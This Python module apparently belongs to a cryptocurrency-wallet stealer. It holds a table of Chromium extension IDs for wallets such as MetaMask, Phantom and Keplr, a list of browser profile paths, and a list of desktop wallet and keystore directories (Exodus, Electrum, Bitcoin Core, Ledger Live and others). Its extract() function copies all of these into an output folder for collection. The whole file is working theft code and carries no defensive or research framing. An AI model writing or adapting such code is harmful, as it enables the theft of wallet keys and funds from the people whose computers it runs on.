"""Crypto wallets: extension stores and desktop wallet files."""

from pathlib import Path

from . import config
from .util import APPDATA, HOME, LOCALAPPDATA, copy_tree, log

# Chromium extension ids -> wallet name (LevelDB "Local Extension Settings")
EXTENSIONS = {
    "nkbihfbeogaeaoehlefnkodbefgpgknn": "metamask",
    "ejbalbakoplchlghecdalmeeeajnimhm": "metamask_old",
    "fhbohimaelbohpjbbldcngcnapndodjp": "binance",
    "hnfanknocfeofbddgcijnmhnfnkdnaad": "coinbase",
    "ibnejdfjmmkpcnlpebklmnkoeoihofec": "tronlink",
    "bfnaelmomeimhlpmgjnjophhpkkoljpa": "phantom",
    "fnjhmkhhmkbjkkabndcnnogagogbneec": "ronin",
    "egjidjbpglichdcondbcbdnbeeppgdph": "trust",
    "ojiookaokjjhcbebhlejhdnlcaanbfab": "solflare",
    "aiifbnbfobpmeekipheeijimdpnlpgpp": "terra",
    "amkmjjmmflddogmhpjloimipbofnfjih": "wombat",
    "ehhalafdhkonjhjngjlhnjfpbmnnijem": "exodus_web",
    "lpfcbjknijpeeillifnkikgncikgfhdo": "nai",
    "cjmkndjhnagcfbpiemnkdpomccnjengf": "keplr",
    "dmkamcknogkgcdfhhbddcghachkejeap": "keplr_old",
    "hpglfhgfnhbgpjdenjgmdgoeiappafln": "guarda",
    "flpiciilemghbmfalicajoolhkkenfel": "icon",
    "bhghoamapcdpbohphigoooaddinpkbai": "authenticator",
    "nphplncapbfnmhipbjhnodlimfjjacja": "math",
}

BROWSER_USERDATA = [
    LOCALAPPDATA / "Google/Chrome/User Data",
    LOCALAPPDATA / "Microsoft/Edge/User Data",
    LOCALAPPDATA / "BraveSoftware/Brave-Browser/User Data",
    APPDATA / "Opera Software/Opera Stable",
    APPDATA / "Opera Software/Opera GX Stable",
    LOCALAPPDATA / "Vivaldi/User Data",
    LOCALAPPDATA / "Yandex/YandexBrowser/User Data",
    LOCALAPPDATA / "Chromium/User Data",
]

# desktop wallets: (name, path, include globs, exclude globs)
DESKTOP = [
    ("Exodus", APPDATA / "Exodus/exodus.wallet", ["*.seco", "*.json", "*.dat"],
     ["*.log", "LOCK", "CURRENT", "MANIFEST-*", "LOG*"]),
    ("Electrum", APPDATA / "Electrum/wallets", ["*"], ["*.log", "LOCK"]),
    ("Atomic", APPDATA / "Atomic/Local Storage/leveldb", ["*"], ["*.log", "LOCK"]),
    ("Coinbase", APPDATA / "Coinbase/Wallet", ["*"], ["*.log", "Cache"]),
    ("Binance", LOCALAPPDATA / "Binance", ["*"], ["*.log", "Cache"]),
    ("Ledger Live", APPDATA / "Ledger Live", ["app.json", "*.json"], ["Cache"]),
    ("Trezor Suite", APPDATA / "@trezor/suite-desktop", ["*"], ["Cache", "*.log"]),
    ("Ethereum keystore", APPDATA / "Ethereum/keystore", ["*"], []),
    ("Geth keystore", APPDATA / "Ethereum/geth/keystore", ["*"], []),
    ("Monero", HOME / "Monero/wallets", ["*"], []),
    ("Bitcoin Core", APPDATA / "Bitcoin/wallets", ["wallet.dat", "*.sqlite"], []),
    ("Litecoin Core", APPDATA / "Litecoin/wallets", ["wallet.dat"], []),
    ("Armory", APPDATA / "Armory", ["*.wallet", "*.watchonly.wallet"], []),
    ("Wasabi", APPDATA / "WalletWasabi/Client/Wallets", ["*.json"], []),
    ("Sparrow", HOME / ".sparrow/wallets", ["*"], []),
    ("Daedalus", APPDATA / "Daedalus Mainnet/wallets", ["*"], []),
    ("Nami", LOCALAPPDATA / "Nami", ["*"], ["Cache"]),
    ("Guarda", APPDATA / "Guarda", ["*"], ["Cache"]),
    ("Jaxx", APPDATA / "com.liberty.jaxx", ["*"], ["Cache"]),
    ("Coinomi", APPDATA / "Coinomi", ["*"], ["Cache"]),
]


def extract(out_dir: Path):
    found = 0
    for user_data in BROWSER_USERDATA:
        if not user_data.is_dir():
            continue
        for profile in _profiles(user_data):
            base = profile / "Local Extension Settings"
            if not base.is_dir():
                continue
            for ext_id, label in EXTENSIONS.items():
                source = base / ext_id
                if not source.is_dir():
                    continue
                dest = out_dir / "extensions" / label / profile.name / _slug(user_data)
                if copy_tree(
                    source, dest,
                    exclude=["*.log", "LOG", "LOCK", "CURRENT", "MANIFEST-*"],
                    max_bytes=config.WALLET_MAX_BYTES,
                ):
                    found += 1
                    log.info("wallet extension: %s (%s)", label, profile.name)

    for name, path, include, exclude in DESKTOP:
        if not path.is_dir():
            continue
        copied = copy_tree(
            path, out_dir / "desktop" / _slug_name(name),
            include=include, exclude=exclude,
            max_bytes=config.WALLET_MAX_BYTES, max_total=20 * 1024 * 1024,
        )
        if copied:
            found += 1
            log.info("wallet: %s (%d bytes)", name, copied)
    return found


def _profiles(user_data: Path):
    default = user_data / "Default"
    if default.is_dir():
        yield default
        yield from (p for p in user_data.glob("Profile *") if p.is_dir())
    else:
        yield user_data


def _slug(path: Path) -> str:
    """Readable, unique-ish name: parent_product, e.g. Google_Chrome."""
    parts = [path.parent.name, path.name]
    if path.name.lower() == "user data":
        parts = [path.parent.name]
    return _slug_name("_".join(parts))


def _slug_name(name: str) -> str:
    return "".join(c if c.isalnum() else "_" for c in name)
